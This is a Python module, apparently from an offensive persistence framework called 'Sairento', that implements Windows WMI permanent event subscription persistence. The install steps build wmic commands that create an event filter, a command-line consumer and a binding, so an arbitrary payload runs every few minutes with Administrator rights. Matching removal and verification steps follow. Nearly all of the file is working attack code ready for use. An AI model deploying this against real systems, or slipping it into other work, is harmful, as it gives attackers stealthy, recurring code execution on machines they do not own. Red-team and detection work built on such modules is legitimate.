"""Windows WMI permanent event subscription persistence."""

from __future__ import annotations

from typing import Dict, List

from ..base import SairentoTechnique, name_param, no_quotes_newlines, payload_param
from ...core.models import Param, ShellStep, Step

WMIC_NS = r"/namespace:\\root\subscription"
BINDING_CREATE = (
    r'wmic ' + WMIC_NS + r' PATH __FilterToConsumerBinding CREATE '
    r'Filter="__EventFilter.Name=\"NAME\"", '
    r'Consumer="CommandLineEventConsumer.Name=\"NAME\""'
)
BINDING_DELETE = (
    r'wmic ' + WMIC_NS + r' PATH __FilterToConsumerBinding WHERE '
    r'"Filter=\"__EventFilter.Name=\\\"NAME\\\"\"" DELETE'
)


class WmiTechnique(SairentoTechnique):
    id = "win-wmi"
    name = "WMI Event Subscription"
    platform = "windows"
    privilege = "admin"
    difficulty = 3
    summary = (
        "Creates a permanent WMI __EventFilter + CommandLineEventConsumer + binding that "
        "runs the payload on an interval (requires Administrator and wmic)."
    )
    params = [
        name_param(),
        payload_param(r"C:\Tools\payload.exe"),
        Param(
            "interval",
            "Interval (minutes)",
            default="5",
            help="Execution interval in minutes (positive integer)",
        ),
    ]

    def extra_validate(self, params: Dict[str, str], action: str) -> List[str]:
        errors: List[str] = []
        if action == "install":
            raw = (params.get("interval") or "").strip()
            if raw:
                try:
                    value = int(raw)
                    if value < 1 or value > 1440:
                        errors.append("parameter 'interval' must be between 1 and 1440 minutes")
                except ValueError:
                    errors.append("parameter 'interval' must be an integer number of minutes")
        errors.extend(no_quotes_newlines(params, ["payload"]))
        return errors

    def install_steps(self, ctx, params) -> List[Step]:
        name = params["name"].strip()
        payload = params["payload"]
        minutes = int((params.get("interval") or "5").strip())
        seconds = minutes * 60
        query = (
            f"SELECT * FROM __InstanceModificationEvent WITHIN {seconds} "
            "WHERE TargetInstance ISA 'Win32_PerfRawData_PerfOS_System'"
        )
        return [
            ShellStep(
                f'wmic {WMIC_NS} PATH __EventFilter CREATE Name="{name}", '
                f'EventNameSpace="root\\cimv2", QueryLanguage="WQL", Query="{query}"',
                "Create WMI event filter",
            ),
            ShellStep(
                f'wmic {WMIC_NS} PATH CommandLineEventConsumer CREATE Name="{name}", '
                f'CommandLineTemplate="{payload}"',
                "Create WMI command-line consumer",
            ),
            ShellStep(
                BINDING_CREATE.replace("NAME", name),
                "Bind WMI filter to consumer",
            ),
        ]

    def remove_steps(self, ctx, params) -> List[Step]:
        name = params["name"].strip()
        return [
            ShellStep(
                BINDING_DELETE.replace("NAME", name) + " >nul 2>&1",
                "Delete WMI binding",
                ignore_error=True,
            ),
            ShellStep(
                f'wmic {WMIC_NS} PATH CommandLineEventConsumer WHERE Name="{name}" DELETE >nul 2>&1',
                "Delete WMI consumer",
                ignore_error=True,
            ),
            ShellStep(
                f'wmic {WMIC_NS} PATH __EventFilter WHERE Name="{name}" DELETE >nul 2>&1',
                "Delete WMI event filter",
                ignore_error=True,
            ),
        ]

    def verify_steps(self, ctx, params) -> List[Step]:
        name = params["name"].strip()
        return [
            ShellStep(
                f'wmic {WMIC_NS} PATH __EventFilter WHERE Name="{name}" GET Name 2>nul '
                f'| findstr /i /c:"{name}" >nul',
                "Query WMI event filter",
            )
        ]
